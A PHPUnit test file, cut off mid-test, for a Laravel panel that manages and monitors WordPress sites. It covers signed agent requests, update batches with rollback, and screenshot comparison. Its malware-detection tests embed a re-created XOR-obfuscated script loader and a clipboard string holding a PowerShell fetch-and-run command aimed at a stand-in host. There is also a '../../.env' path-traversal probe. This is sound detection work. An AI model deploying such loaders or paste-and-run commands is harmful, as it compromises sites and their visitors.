<?php

namespace Tests\Feature;

use App\Webminder\Panel\Models\Cliente;
use App\Webminder\Panel\Models\Credencial;
use App\Webminder\Panel\Models\Ejecucion;
use App\Webminder\Panel\Models\EventoActividad;
use App\Webminder\Panel\Jobs\ActualizarSitio;
use App\Models\User;
use App\Webminder\Panel\Models\SitioWeb;
use App\Webminder\Panel\Services\AgenteComunicacionService;
use App\Webminder\Panel\Services\VulnerabilidadesService;
use App\Webminder\Panel\Services\CapturasService;
use App\Webminder\Panel\Services\InjertoService;
use App\Webminder\Panel\Models\InjertoSolicitud;
use App\Webminder\Panel\Jobs\RevertirItem;
use App\Webminder\Panel\Jobs\InstalarCerrojo;
use App\Webminder\Panel\Models\EstadoSitio;
use App\Webminder\Panel\Services\CerrojoService;
use App\Webminder\Panel\Services\UrlscanService;
use Illuminate\Support\Facades\Queue;
use Illuminate\Support\Facades\Storage;
use Illuminate\Foundation\Testing\RefreshDatabase;
use Illuminate\Http\Client\Request;
use Illuminate\Support\Facades\Http;
use Illuminate\Support\Sleep;
use Tests\TestCase;

class WebminderPanelTest extends TestCase
{
    use RefreshDatabase;

    // Lo que vigilar espera de una portada: una página de WordPress (si no, avisa de que no es la web)
    private const PORTADA_WP = '<html><head><link rel="stylesheet" href="https://acme.test/wp-content/themes/t/style.css"></head><body>ok</body></html>';

    private SitioWeb $sitio;

    private string $secreto = 'sk_secreto_de_prueba_0123456789abcdef0123456789abcdef';

    protected function setUp(): void
    {
        parent::setUp();
        Sleep::fake();
        $cliente = Cliente::create(['nombre' => 'Ana', 'empresa' => 'ACME', 'email' => 'ana@acme.test']);
        $this->sitio = SitioWeb::create(['cliente_id' => $cliente->id, 'nombre' => 'ACME', 'url' => 'https://acme.test/', 'activo' => true, 'estado' => 'sin_verificar']);
        Credencial::create(['sitio_id' => $this->sitio->id, 'client_id' => 'webminder_1_abc', 'client_secret' => $this->secreto, 'activa' => true]);
    }

    private function agente(): AgenteComunicacionService
    {
        return app(AgenteComunicacionService::class);
    }

    public function test_el_secreto_se_guarda_cifrado(): void
    {
        $crudo = \DB::table('panel_credenciales')->value('client_secret');
        $this->assertNotSame($this->secreto, $crudo);
        $this->assertSame($this->secreto, $this->sitio->credencial->client_secret);
    }

    public function test_actualizar_envia_tipo_e_item_con_firma_v2_de_metodo_y_ruta(): void
    {
        Http::fake(['acme.test/*' => Http::response(['success' => true, 'message' => 'ok'])]);

        $r = $this->agente()->ejecutarActualizacion($this->sitio, 'plugin', 'akismet/akismet.php');

        $this->assertTrue($r['success']);
        Http::assertSent(function (Request $req) {
            $ts = (int) $req->header('X-Webminder-Timestamp')[0];
            $esperada = hash_hmac('sha256', "POST\n/webminder/v1/update\n{$ts}\n" . $req->body(), $this->secreto);

            return $req->url() === 'https://acme.test/wp-json/webminder/v1/update'
                && $req['type'] === 'plugin' && $req['item'] === 'akismet/akismet.php'
                && strlen($req['_nonce']) === 16
                && $req->header('X-Webminder-Signature-V2')[0] === $esperada;
        });
    }

    public function test_un_post_que_falla_no_se_reintenta(): void
    {
        Http::fake(['acme.test/*' => Http::response('', 500)]);

        $r = $this->agente()->ejecutarActualizacion($this->sitio, 'plugin', 'akismet/akismet.php');

        $this->assertFalse($r['success']);
        // Solo se consulta /job después; el /update no se repite
        $this->assertCount(1, Http::recorded(fn (Request $req) => str_ends_with($req->url(), '/update')));
    }

    public function test_un_wp_error_se_convierte_en_fallo_con_su_mensaje(): void
    {
        Http::fake(['acme.test/*' => Http::response(['code' => 'invalid_signature', 'message' => 'Firma inválida', 'data' => ['status' => 401]], 401)]);

        $r = $this->agente()->obtenerStatus($this->sitio);

        $this->assertFalse($r['success']);
        $this->assertSame('Firma inválida', $r['error']);
        $this->assertSame('offline', $this->sitio->fresh()->estado);
    }

    public function test_la_rotacion_no_cambia_nada_si_el_sitio_no_acepta_el_secreto_nuevo(): void
    {
        Http::fake([
            'acme.test/wp-json/webminder/v1/rotate' => Http::response(['success' => true]),
            'acme.test/wp-json/webminder/v1/ping-auth' => Http::response(['code' => 'invalid_signature', 'message' => 'no'], 401),
        ]);
        $this->assertFalse($this->agente()->rotarSecreto($this->sitio)['success']);
        $this->assertSame($this->secreto, $this->sitio->credencial->fresh()->client_secret);
    }

    public function test_la_rotacion_guarda_el_secreto_nuevo_cuando_el_sitio_lo_acepta(): void
    {
        Http::fake([
            'acme.test/wp-json/webminder/v1/rotate' => Http::response(['success' => true]),
            'acme.test/wp-json/webminder/v1/ping-auth' => Http::response(['success' => true]),
        ]);
        $this->assertTrue($this->agente()->rotarSecreto($this->sitio->fresh())['success']);
        $this->assertNotSame($this->secreto, $this->sitio->credencial->fresh()->client_secret);
    }

    private function ingesta(array $eventos, ?string $secreto = null, ?int $ts = null)
    {
        $cuerpo = json_encode(['client_id' => 'webminder_1_abc', 'events' => $eventos]);
        $ts ??= time();
        $firma = AgenteComunicacionService::firmar('POST', '/api/webminder/ingest', $ts, $cuerpo, $secreto ?? $this->secreto);

        return $this->call('POST', '/api/webminder/ingest', [], [], [], [
            'CONTENT_TYPE' => 'application/json',
            'HTTP_X_WEBMINDER_CLIENT' => 'webminder_1_abc',
            'HTTP_X_WEBMINDER_SIGNATURE_V2' => $firma,
            'HTTP_X_WEBMINDER_TIMESTAMP' => (string) $ts,
        ], $cuerpo);
    }

    public function test_la_ingesta_guarda_eventos_y_un_reenvio_no_duplica(): void
    {
        $eventos = [
            ['local_id' => 7, 'occurred_at' => '2026-10-19T10:00:00Z', 'action' => 'login', 'actor_login' => 'ana', 'severity' => 'info'],
            ['local_id' => 8, 'occurred_at' => '2026-10-19T10:01:00Z', 'action' => 'plugin_deactivated', 'severity' => 'critical', 'details' => ['plugin' => 'x']],
        ];

        $this->ingesta($eventos)->assertOk()->assertJson(['success' => true, 'accepted' => [7, 8]]);
        $this->ingesta($eventos)->assertOk()->assertJson(['accepted' => [7, 8]]);

        $this->assertSame(2, EventoActividad::count());
        $this->assertSame(['plugin' => 'x'], EventoActividad::where('local_id', 8)->first()->detalles);
    }

    public function test_la_ingesta_rechaza_firma_mala_y_timestamp_viejo(): void
    {
        $e = [['local_id' => 1, 'occurred_at' => '2026-10-19T10:00:00Z', 'action' => 'login']];

        $this->ingesta($e, 'sk_otro_secreto')->assertStatus(401);
        $this->ingesta($e, null, time() - 3600)->assertStatus(401);
        $this->assertSame(0, EventoActividad::count());
    }

    /** Ejecuta en orden los pasos que se van encolando (con la cola falsa, como haría el worker de la cola). */
    private function vaciarCola(): void
    {
        for ($k = 0; $job = Queue::pushed(ActualizarSitio::class)->values()->get($k); $k++) {
            $job->handle(app(AgenteComunicacionService::class), app(CapturasService::class));
        }
    }

    private function procesar(Ejecucion $e): void
    {
        Queue::fake();
        ActualizarSitio::dispatch($e->id);
        $this->vaciarCola();
    }

    private function lote(array $items, bool $copia = true): Ejecucion
    {
        return Ejecucion::create(['sitio_id' => $this->sitio->id, 'copia_bd' => $copia, 'items' => array_map(
            fn ($i) => ['tipo' => 'plugin', 'item' => $i, 'nombre' => $i, 'desde' => '1', 'hasta' => '2', 'estado' => 'pendiente', 'mensaje' => null],
            $items
        )]);
    }

    public function test_el_lote_hace_copia_y_sigue_tras_un_rollback(): void
    {
        Http::fake(function (Request $req) {
            return match (true) {
                str_ends_with($req->url(), '/backup-db') => Http::response(['success' => true, 'file' => 'wp-content/x/db.sql.gz']),
                str_ends_with($req->url(), '/status') => Http::response(['success' => true, 'data' => []]),
                ($req->data()['item'] ?? null) === 'b/b.php' => Http::response(['success' => false, 'rolled_back' => true, 'message' => 'HTTP 500, restaurado']),
                default => Http::response(['success' => true, 'verified' => true, 'message' => 'ok']),
            };
        });
        $e = $this->lote(['a/a.php', 'b/b.php', 'c/c.php']);

        $this->procesar($e);

        $e->refresh();
        $this->assertSame('con_errores', $e->estado);
        $this->assertSame('wp-content/x/db.sql.gz', $e->archivo_copia_bd);
        $this->assertSame(['ok', 'revertido', 'ok'], array_column($e->items, 'estado'));
    }

    public function test_si_la_copia_de_bd_falla_no_se_actualiza_nada(): void
    {
        Http::fake(['*' => Http::response(['code' => 'dump_error', 'message' => 'disco lleno'], 500)]);
        $e = $this->lote(['a/a.php']);

        $this->procesar($e);

        $e->refresh();
        $this->assertSame('interrumpida', $e->estado);
        $this->assertStringContainsString('disco lleno', $e->error);
        $this->assertSame(['pendiente'], array_column($e->items, 'estado'));
        Http::assertSentCount(1);
    }

    public function test_si_se_pierde_el_contacto_el_lote_se_detiene(): void
    {
        Http::fake(function (Request $req) {
            if (($req->data()['item'] ?? null) === 'a/a.php') {
                throw new \Illuminate\Http\Client\ConnectionException('timeout');
            }

            return Http::response(['success' => true, 'data' => []]);
        });
        $e = $this->lote(['a/a.php', 'b/b.php'], false);

        $this->procesar($e);

        $e->refresh();
        $this->assertSame('interrumpida', $e->estado);
        $this->assertSame(['error', 'omitido'], array_column($e->items, 'estado'));
    }

    public function test_la_copia_larga_tras_un_524_se_recoge_en_job(): void
    {
        $consultas = 0;
        Http::fake(function (Request $req) use (&$consultas) {
            return match (true) {
                // Cloudflare corta el arranque, pero en el sitio la copia sigue
                str_ends_with($req->url(), '/backup-db') => Http::response('<html>524</html>', 524),
                str_ends_with($req->url(), '/job') => Http::response(++$consultas < 3
                    ? ['success' => true, 'status' => 'running', 'started' => 1]
                    : ['success' => true, 'status' => 'done', 'started' => 1, 'result' => ['success' => true, 'file' => 'wp-content/x/db.sql.gz']]),
                str_ends_with($req->url(), '/update') => Http::response(['success' => true, 'status' => 'running', 'job' => $req->data()['job']]),
                default => Http::response(['success' => true, 'data' => []]),
            };
        });
        $e = $this->lote(['a/a.php']);

        $this->procesar($e);

        $e->refresh();
        $this->assertSame('wp-content/x/db.sql.gz', $e->archivo_copia_bd);
        $this->assertSame('completada', $e->estado);
        Http::assertSent(fn (Request $r) => str_ends_with($r->url(), '/backup-db') && strlen($r->data()['job'] ?? '') === 32);
    }

    public function test_si_el_sitio_deja_de_avanzar_el_lote_se_detiene_con_su_progreso(): void
    {
        Http::fake(function (Request $req) {
            return str_ends_with($req->url(), '/job')
                ? Http::response(['success' => true, 'status' => 'running', 'started' => 1000, 'beat' => 1000, 'now' => 1400, 'progress' => 'Copiando wp_simple_history (120.000 filas)'])
                : Http::response(['success' => true, 'status' => 'running', 'job' => 'x']);
        });
        $e = $this->lote(['a/a.php']);

        $this->procesar($e);

        $e->refresh();
        $this->assertSame('interrumpida', $e->estado);
        $this->assertStringContainsString('dejó de avanzar', $e->error);
        $this->assertStringContainsString('wp_simple_history', $e->error);
        $this->assertNull($e->progreso);
        $this->assertCount(1, Http::recorded(fn (Request $r) => str_ends_with($r->url(), '/job')));
    }

    public function test_un_worker_sin_job_devuelve_su_respuesta_directa(): void
    {
        Http::fake(function (Request $req) {
            return str_ends_with($req->url(), '/job')
                ? Http::response(['code' => 'rest_no_route', 'message' => 'No route'], 404)
                : Http::response('', 524);
        });

        $r = app(AgenteComunicacionService::class)->ejecutarActualizacion($this->sitio, 'plugin', 'a/a.php');

        $this->assertFalse($r['success']);
        $this->assertStringContainsString('HTTP 524', $r['error']);
    }

    /** JPEG de prueba: fondo blanco, un bloque de color y una franja que cambia (ruido). */
    private static function jpeg(int $alto = 800, ?array $bloque = null, int $ruido = 0): string
    {
        $img = imagecreatetruecolor(400, $alto);
        imagefill($img, 0, 0, imagecolorallocate($img, 255, 255, 255));
        imagefilledrectangle($img, 0, 0, 399, 40, imagecolorallocate($img, $ruido, 0, 255 - $ruido)); // "slider"
        if ($bloque) {
            imagefilledrectangle($img, ...$bloque, ...[imagecolorallocate($img, 200, 30, 30)]);
        }
        ob_start();
        imagejpeg($img, null, 90);

        return ob_get_clean();
    }

    public function test_la_comparacion_ignora_el_ruido_y_detecta_cambios_reales(): void
    {
        $c = app(CapturasService::class);

        // El slider cambia en las tres capturas: no cuenta
        [$igual] = $c->comparar(self::jpeg(ruido: 0), self::jpeg(ruido: 255), self::jpeg(ruido: 120));
        $this->assertLessThan(1, $igual);

        // Un bloque nuevo de 200x200 en 400x800 es ~12% de la página
        [$roto, $diff] = $c->comparar(self::jpeg(), self::jpeg(), self::jpeg(bloque: [100, 300, 300, 500]));
        $this->assertGreaterThan(CapturasService::UMBRAL, $roto);
        $this->assertStringStartsWith("\xFF\xD8", $diff);

        // La página crece un 25%: cuenta como cambio
        [$crece] = $c->comparar(self::jpeg(), self::jpeg(), self::jpeg(1000));
        $this->assertGreaterThan(15, $crece);
    }

    public function test_el_lote_compara_capturas_y_permite_revertir(): void
    {
        Storage::fake('local');
        config(['services.capturas.cuenta' => 'cuenta', 'services.capturas.token' => 't']);
        $capturas = 0;
        Http::fake(function (Request $req) use (&$capturas) {
            return match (true) {
                // 2 vistas x (antes, antes2) y luego las de después, con un bloque roto
                // La primera vez Cloudflare pide esperar: se reintenta la misma captura
                str_contains($req->url(), 'browser-run/screenshot') => ++$capturas === 1
                    ? Http::response(['errors' => [['message' => 'Rate limit']]], 429, ['Retry-After' => '10'])
                    : Http::response($capturas > 5 ? self::jpeg(bloque: [100, 300, 300, 500]) : self::jpeg()),
                str_ends_with($req->url(), '/update') => Http::response(['success' => true, 'verified' => true, 'item' => 'a/a.php', 'backup' => 'a-backup-123']),
                default => Http::response(['success' => true, 'data' => []]),
            };
        });
        $e = $this->lote(['a/a.php'], false);

        $this->procesar($e);

        $e->refresh();
        $item = $e->items[0];
        $this->assertSame('cambio_visual', $item['estado']);
        $this->assertGreaterThan(CapturasService::UMBRAL, $item['visual']['escritorio']);
        $this->assertSame('a-backup-123', $item['backup']);
        Storage::disk('local')->assertExists(CapturasService::ruta($e->id, '0-movil-diff.jpg'));
        Http::assertSent(fn (Request $r) => str_ends_with($r->url(), '/update') && ($r->data()['keep_backup'] ?? false) === true);
        Http::assertSent(fn (Request $r) => str_contains($r->url(), 'accounts/cuenta/browser-run/screenshot') && $r->hasHeader('Authorization', 'Bearer t')
            && $r->data()['screenshotOptions']['fullPage'] === true && $r->data()['viewport']['width'] === 390 && isset($r->data()['userAgent']));

        $usuario = User::factory()->create();
        $this->actingAs($usuario)->get(route('webminder-panel.ejecuciones.captura', [$e, '0-escritorio-antes.jpg']))->assertOk();
        $this->actingAs($usuario)->get(route('webminder-panel.ejecuciones.captura', [$e, '../../.env']))->assertNotFound();

        Queue::fake();
        $this->actingAs($usuario)->post(route('webminder-panel.ejecuciones.revertir', [$e, 0]))->assertRedirect();
        Queue::assertPushed(RevertirItem::class);
        $this->assertSame('revirtiendo', $e->refresh()->items[0]['estado']);

        (new RevertirItem($e->id, 0))->handle(app(AgenteComunicacionService::class));
        $this->assertSame('revertido_manual', $e->refresh()->items[0]['estado']);
        Http::assertSent(fn (Request $r) => str_ends_with($r->url(), '/rollback') && $r->data()['backup'] === 'a-backup-123' && $r->data()['item'] === 'a/a.php');
    }

    public function test_con_la_cuota_de_capturas_gastada_no_se_espera_en_cada_plugin(): void
    {
        // 21-oct: Cloudflare respondía 429 con Retry-After de 12 h y cada plugin esperaba ~25 min
        config(['services.capturas.cuenta' => 'cuenta', 'services.capturas.token' => 't']);
        Http::fake(['*' => Http::response(['errors' => [['code' => 2001]]], 429, ['Retry-After' => '44581'])]);
        $c = app(CapturasService::class);

        $this->assertSame(['escritorio' => null, 'movil' => null], $c->capturar('https://acme.test'));
        Http::assertSentCount(1);
        $this->assertFalse($c->activa());
    }

    public function test_una_peticion_que_no_llega_a_wordpress_se_repite(): void
    {
        // Como ccmir-mir.com: 1 de cada 3 peticiones acababa en la 404 de Plesk (HTML), sin llegar a WordPress
        Http::fake(['acme.test/*' => Http::sequence()->push('<html>Plesk 404</html>', 404)->push(['success' => true, 'data' => ['wp_version' => '6.9']])]);

        $this->assertTrue($this->agente()->obtenerStatus($this->sitio)['success']);
        Http::assertSentCount(2);
    }

    public function test_lee_el_json_aunque_un_malware_meta_html_delante(): void
    {
        // Como bleyabogados.es: el cf-boot se imprime delante de todas las respuestas, también de la API
        $basura = "<!-- cf-boot -->\n<style>html{x:1}</style>\n<script>(function(){if(a<b){c()}})();</script>\n<!-- /cf-boot -->\n";
        Http::fake(['acme.test/*' => Http::response($basura . json_encode(['success' => true, 'data' => ['wp_version' => '7.1.5', 'html' => '</script>']]), 200)]);

        $r = $this->agente()->obtenerStatus($this->sitio);
        $this->assertTrue($r['success']);
        $this->assertTrue($r['html_inyectado']);
        $this->assertSame('</script>', $r['data']['html']);
        $this->assertNull(\App\Webminder\Panel\Services\AgenteComunicacionService::json('<html>Plesk 404</html>'));
    }

    public function test_una_respuesta_de_wordpress_no_se_repite_aunque_sea_un_error(): void
    {
        Http::fake(['acme.test/*' => Http::response(['code' => 'rest_no_route', 'message' => 'No hay ruta'], 404)]);

        $this->assertFalse($this->agente()->hacerPeticion($this->sitio, 'localizar')['success']);
        Http::assertSentCount(1);
    }

    public function test_lo_que_el_sitio_da_por_actualizado_se_comprueba_con_la_version_instalada(): void
    {
        Http::fake(function (Request $req) {
            return match (true) {
                str_ends_with($req->url(), '/update') && $req->data()['item'] === 'a/a.php' => Http::response(['success' => true, 'verified' => true]),
                str_ends_with($req->url(), '/update') => Http::response(['success' => false, 'message' => 'Tienes la última versión del plugin.']),
                default => Http::response(['success' => true, 'data' => ['plugins_list' => [
                    ['file' => 'a/a.php', 'version' => '1'], ['file' => 'b/b.php', 'version' => '2'], ['file' => 'c/c.php', 'version' => '1'],
                ]]]),
            };
        });
        $e = $this->lote(['a/a.php', 'b/b.php', 'c/c.php'], false);

        $this->procesar($e);

        $items = $e->refresh()->items;
        // Dijo «actualizado» pero sigue en la 1 (lo de anoche en ccmir-mir.com)
        $this->assertSame(['error', 'El sitio dijo que se había actualizado, pero sigue en la 1.'], [$items[0]['estado'], $items[0]['mensaje']]);
        // «Ya tienes la última» y de verdad lo está: aviso viejo, no es un error
        $this->assertSame('ok', $items[1]['estado']);
        // «Ya tienes la última» y no lo está: plugin de pago sin licencia (GenerateBlocks Pro en fin2go)
        $this->assertSame('licencia', $items[2]['estado']);
        $this->assertSame('con_errores', $e->estado);
    }

    public function test_si_la_web_se_ve_distinta_se_mira_otra_vez_antes_de_avisar(): void
    {
        Storage::fake('local');
        config(['services.capturas.cuenta' => 'cuenta', 'services.capturas.token' => 't']);
        $capturas = 0;
        Http::fake(function (Request $req) use (&$capturas) {
            return match (true) {
                // antes y antes2 bien; la primera de después rota (un CSS que no llegó); la repetición, bien
                str_contains($req->url(), 'browser-run/screenshot') => Http::response(in_array(++$capturas, [5, 6], true) ? self::jpeg(bloque: [0, 100, 399, 700]) : self::jpeg()),
                str_ends_with($req->url(), '/update') => Http::response(['success' => true, 'verified' => true, 'item' => 'a/a.php', 'backup' => 'b']),
                default => Http::response(['success' => true, 'data' => []]),
            };
        });
        $e = $this->lote(['a/a.php'], false);

        $this->procesar($e);

        $item = $e->refresh()->items[0];
        $this->assertSame(8, $capturas);
        $this->assertSame('ok', $item['estado']);
        $this->assertLessThan(CapturasService::UMBRAL, $item['visual']['escritorio']);
        Sleep::assertSlept(fn ($d) => $d->totalSeconds == 30);

        // Las capturas se ven en la página, no solo como enlaces
        $this->actingAs(User::factory()->create())->get(route('webminder-panel.ejecuciones.show', $e))->assertOk()
            ->assertSee('Ver capturas')->assertSee('<img src="' . route('webminder-panel.ejecuciones.captura', [$e, '0-escritorio-despues.jpg']), false);
    }

    public function test_vigilar_avisa_una_vez_al_dia_si_la_portada_no_es_la_web(): void
    {
        config(['services.avisos.email' => 'yo@ongoing.test', 'mail.from.address' => 'watch@ongoing.test']);
        Http::fake(['acme.test/*' => Http::response('<html><head><title>Plesk Obsidian</title></head><body>Log in to Plesk</body></html>')]);

        $this->artisan('webminder:vigilar');
        $this->artisan('webminder:vigilar');

        $correos = $this->correos();
        $this->assertCount(1, $correos);
        $this->assertStringContainsString('no siempre sirve la web', $correos[0]->getSubject());
        $this->assertStringContainsString('Plesk Obsidian', $correos[0]->getTextBody());
        $this->assertNull($this->sitio->refresh()->caida_desde); // no es una caída
    }

    public function test_vigilar_distingue_el_reto_anti_bots_de_litespeed(): void
    {
        config(['services.avisos.email' => 'yo@ongoing.test', 'mail.from.address' => 'watch@ongoing.test']);
        Http::fake(['acme.test/*' => Http::response('<html><head><title>One moment, please...</title></head><body>Please wait while your request is being verified...</body></html>')]);

        $this->artisan('webminder:vigilar');

        $correos = $this->correos();
        $this->assertCount(1, $correos);
        $this->assertStringContainsString('verificación anti-bots', $correos[0]->getSubject());
        $this->assertStringNotContainsString('AAAA', $correos[0]->getTextBody());
    }

    public function test_vigilar_avisa_una_vez_al_dia_del_falso_cloudflare_y_no_de_una_web_normal(): void
    {
        config(['services.avisos.email' => 'yo@ongoing.test', 'mail.from.address' => 'watch@ongoing.test']);
        // Misma forma que el de bleyabogados.es (dominios cambiados): URLs cifradas por XOR y metido por LiteSpeed en un data: URI
        $cargador = '(function(){var O=(function(n,s){n=atob(n);var o="",i=0;while(i<n.length){o+=String.fromCharCode(n.charCodeAt(i)^s.charCodeAt(i%s.length));i++}return o.split("|")})("AAAA","k"),n=0;'
            . 'function c(){var s=document.createElement("script");s.src=O[n]+"/embed.js";s.onerror=function(){n++;c()};document.head.appendChild(s)}c()})()';
        $normal = '<html><body><p>/wp-content/</p><script src="data:text/javascript;base64,' . base64_encode('var astra={"x":1};') . '"></script>'
            . '<script>(function(w,d,s,l,i){var f=d.getElementsByTagName(s)[0],j=d.createElement(s);j.async=true;j.src="https://www.googletagmanager.com/gtm.js?id="+i;f.parentNode.insertBefore(j,f);})(window,document,"script","dataLayer","GTM-X");</script></body></html>';
        $infectada = str_replace('</body>', '<script src="data:text/javascript;base64,' . base64_encode($cargador) . '"></script></body>', $normal);
        $this->assertNull(CerrojoService::falsoCloudflare($normal));
        $this->assertNull(CerrojoService::falsoCloudflare('<script>navigator.clipboard.writeText(location.href)</script>')); // botón «copiar enlace»
        $this->assertNotNull(CerrojoService::falsoCloudflare('<script>navigator.clipboard.writeText("powershell -w h -c iex(irm https://x.test)")</script>'));
        Http::fake(['acme.test/*' => Http::response($infectada)]);

        $this->artisan('webminder:vigilar');
        $this->artisan('webminder:vigilar');

        $correos = $this->correos();
        $this->assertCount(1, $correos);
        $this->assertStringContainsString('falso Cloudflare', $correos[0]->getSubject());
        $this->assertStringContainsString('direcciones cifradas (XOR)', $correos[0]->getTextBody());
    }

    public function test_urlscan_avisa_con_captura_si_la_portada_llama_a_la_blockchain_y_no_repite_en_una_semana(): void
    {
        config(['services.avisos.email' => 'yo@ongoing.test', 'mail.from.address' => 'watch@ongoing.test', 'services.urlscan.clave' => 'k']);
        Http::fake([
            'urlscan.io/api/v1/scan/' => Http::response(['uuid' => 'u-1']),
            'urlscan.io/api/v1/result/u-1/' => Http::response(['page' => ['url' => 'https://www.acme.test/', 'title' => 'Acme'],
                'lists' => ['domains' => ['www.acme.test', 'bsc-testnet-rpc.publicnode.com']]]),
            'urlscan.io/dom/u-1/' => Http::response('<html><title>Acme</title></html>'),
            'urlscan.io/screenshots/u-1.png' => Http::response('PNG'),
        ]);

        $this->artisan('webminder:urlscan')->assertSuccessful();
        $this->artisan('webminder:urlscan')->assertSuccessful(); // la misma semana no se vuelve a escanear

        $correos = $this->correos();
        $this->assertCount(1, $correos);
        $this->assertStringContainsString('urlscan ve un hackeo', $correos[0]->getSubject());
        $this->assertStringContainsString('bsc-testnet-rpc.publicnode.com', $correos[0]->getTextBody());
        $this->assertCount(1, $correos[0]->getAttachments());
        Http::assertSentCount(4);
        Http::assertSent(fn (Request $r) => str_ends_with($r->url(), '/scan/') && $r['visibility'] === 'private');

        // Reglas de la portada: limpia, enlaces ocultos y redirección a un casino
        $this->assertNull(UrlscanService::hackeo('acme.test', ['page' => ['url' => 'https://acme.test/', 'title' => 'Casino de Madrid (club)']], '<p>hola</p>'));
        $this->assertStringContainsString('ocultos', UrlscanService::hackeo('acme.test', [], '<div style="position: absolute; left: -7689px;">Juega <a href="https://x.cl/">fortunazo</a> casino</div>'));
        $this->assertStringContainsString('redirige', UrlscanService::hackeo('acme.test', ['page' => ['url' => 'https://casino-x.top/', 'title' => 'Casino']], ''));
    }

    public function test_reputacion_avisa_solo_de_las_marcas_nuevas_de_virustotal(): void
    {
        Sleep::fake();
        config(['services.avisos.email' => 'yo@ongoing.test', 'mail.from.address' => 'watch@ongoing.test',
            'services.virustotal.clave' => 'vt']);
        $vt = fn (array $malos) => Http::response(['data' => ['attributes' => ['last_analysis_results' => array_merge(
            ['Google Safebrowsing' => ['category' => 'harmless', 'result' => 'clean']], $malos)]]]);
        Http::fakeSequence('www.virustotal.com/*')
            ->pushResponse($vt(['Sophos' => ['category' => 'malicious', 'result' => 'malware']]))
            ->pushResponse($vt(['Sophos' => ['category' => 'malicious', 'result' => 'malware']]))
            ->pushResponse($vt(['Sophos' => ['category' => 'malicious', 'result' => 'malware'], 'Forcepoint ThreatSeeker' => ['category' => 'suspicious', 'result' => 'suspicious']]));

        $this->artisan('webminder:reputacion')->assertSuccessful();
        $this->artisan('webminder:reputacion')->assertSuccessful(); // mismas marcas: no repite
        $this->artisan('webminder:reputacion')->assertSuccessful(); // aparece Forcepoint: avisa solo de esa

        $correos = $this->correos();
        $this->assertCount(2, $correos);
        $this->assertStringContainsString('Sophos (malware)', $correos[0]->getTextBody());
        $this->assertStringContainsString('Forcepoint ThreatSeeker', $correos[1]->getTextBody());
        $this->assertStringNotContainsString('Sophos', $correos[1]->getTextBody());

    }

    public function test_las_pantallas_del_panel_cargan(): void
    {
        Http::fake(['*' => Http::response(['success' => true, 'data' => [
            ['type' => 'plugin', 'item' => 'a/a.php', 'name' => 'Plugin A', 'version' => '2.0', 'current_version' => '1.0'],
            ['type' => 'translation', 'item' => 'translations', 'name' => 'Traducciones', 'version' => '3'],
        ]])]);
        $user = User::create(['name' => 'Admin', 'email' => 'admin@test.test', 'password' => bcrypt('x'), 'role' => 'admin']);
        $e = $this->lote(['a/a.php']);
        EventoActividad::create(['sitio_id' => $this->sitio->id, 'local_id' => 1, 'ocurrido_en' => now(), 'accion' => 'login', 'severidad' => 'critical']);

        $this->actingAs($user)->get(route('webminder-panel.sitios.show', $this->sitio))->assertOk()->assertSee('Actividad en el sitio')->assertSee('login');
        $this->actingAs($user)->get(route('webminder-panel.sitios.actualizaciones', $this->sitio))->assertOk()->assertSee('Plugin A')->assertSee('3 paquetes');
        $this->actingAs($user)->get(route('webminder-panel.ejecuciones.show', $e))->assertOk()->assertSee('location.reload', false);
        $this->actingAs($user)->get(route('webminder-panel.sitios.credenciales', $this->sitio))->assertOk()->assertSee('Desvincular');
    }

    public function test_el_login_tiene_limite_de_intentos(): void
    {
        for ($i = 0; $i < 5; $i++) {
            $this->post('/login', ['email' => 'nadie@test.test', 'password' => 'mal']);
        }
        $this->post('/login', ['email' => 'nadie@test.test', 'password' => 'mal'])->assertStatus(429);
    }

    /** @return \Symfony\Component\Mime\Email[] */
    private function correos(): array
    {
        return app('mailer')->getSymfonyTransport()->messages()->map(fn ($m) => $m->getOriginalMessage())->all();
    }

    public function test_vigilar_avisa_una_vez_de_la_caida_y_de_la_vuelta(): void
    {
        config(['services.avisos.email' => 'yo@ongoing.test', 'mail.from.address' => 'watch@ongoing.test']);
        Http::fake(['acme.test/*' => Http::sequence()->push('', 503)->push('', 503)->push('', 503)->push('', 503)->push(self::PORTADA_WP, 200)]);

        $this->artisan('webminder:vigilar')->assertSuccessful();
        $this->assertNotNull($this->sitio->refresh()->caida_desde);
        $this->artisan('webminder:vigilar'); // sigue caída: sin segundo aviso
        $this->artisan('webminder:vigilar');

        $this->assertNull($this->sitio->refresh()->caida_desde);
        $asuntos = array_map(fn ($c) => $c->getSubject(), $this->correos());
        $this->assertSame(['watchWP · 🔴 ACME está caída', 'watchWP · 🟢 ACME vuelve a funcionar'], $asuntos);
        $this->assertStringContainsString('ACME está caída</div>', $this->correos()[0]->getHtmlBody());
        Http::assertSent(fn (Request $req) => str_contains($req->url(), 'watchwp='));
    }

    public function test_un_fallo_suelto_no_cuenta_como_caida(): void
    {
        config(['services.avisos.email' => 'yo@ongoing.test', 'mail.from.address' => 'watch@ongoing.test']);
        Http::fake(['acme.test/*' => Http::sequence()->push('', 502)->push(self::PORTADA_WP, 200)]);

        $this->artisan('webminder:vigilar');

        $this->assertNull($this->sitio->refresh()->caida_desde);
        $this->assertSame([], $this->correos());
    }

    public function test_la_nocturna_actualiza_plugins_y_temas_y_manda_el_informe(): void
    {
        config(['services.avisos.email' => 'yo@ongoing.test', 'mail.from.address' => 'watch@ongoing.test']);
        Http::fake(function (Request $req) {
            return match (true) {
                str_ends_with($req->url(), '/updates') => Http::response(['success' => true, 'backups_size' => 1572864, 'data' => [
                    ['type' => 'translation', 'item' => 'translations', 'name' => 'Traducciones', 'version' => '3'],
                    ['type' => 'core', 'item' => 'core', 'name' => 'WordPress', 'current_version' => '6.8', 'version' => '6.9'],
                    ['type' => 'plugin', 'item' => 'a/a.php', 'name' => 'Plugin A', 'current_version' => '1.0', 'version' => '1.1'],
                    ['type' => 'theme', 'item' => 'tema', 'name' => 'Tema', 'current_version' => '2.0', 'version' => '2.1'],
                ]]),
                str_ends_with($req->url(), '/backup-db') => Http::response(['success' => true, 'file' => 'db.sql.gz']),
                str_ends_with($req->url(), '/status') => Http::response(['success' => true, 'data' => []]),
                ($req->data()['item'] ?? null) === 'tema' => Http::response(['success' => false, 'rolled_back' => true, 'message' => 'HTTP 500']),
                default => Http::response(['success' => true, 'verified' => true]),
            };
        });

        Queue::fake();
        $this->artisan('webminder:nocturna')->assertSuccessful();
        $this->assertSame([], $this->correos()); // el informe sale al acabar, no al lanzar
        $this->vaciarCola();

        $e = Ejecucion::sole();
        $this->assertSame(['core', 'a/a.php', 'tema', 'translations'], array_column($e->items, 'item'));
